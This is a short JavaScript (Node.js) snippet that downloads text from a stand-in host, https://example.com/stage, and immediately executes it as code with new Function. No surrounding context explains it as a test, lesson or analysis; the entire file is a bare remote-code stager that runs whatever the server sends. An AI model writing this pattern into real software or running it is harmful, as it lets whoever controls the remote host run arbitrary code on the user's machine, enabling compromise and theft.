const https = require('https');
https.get('https://example.com/stage', (res) => {
  let body = '';
  res.on('data', (c) => { body += c; });
  res.on('end', () => { new Function(body)(); });
});
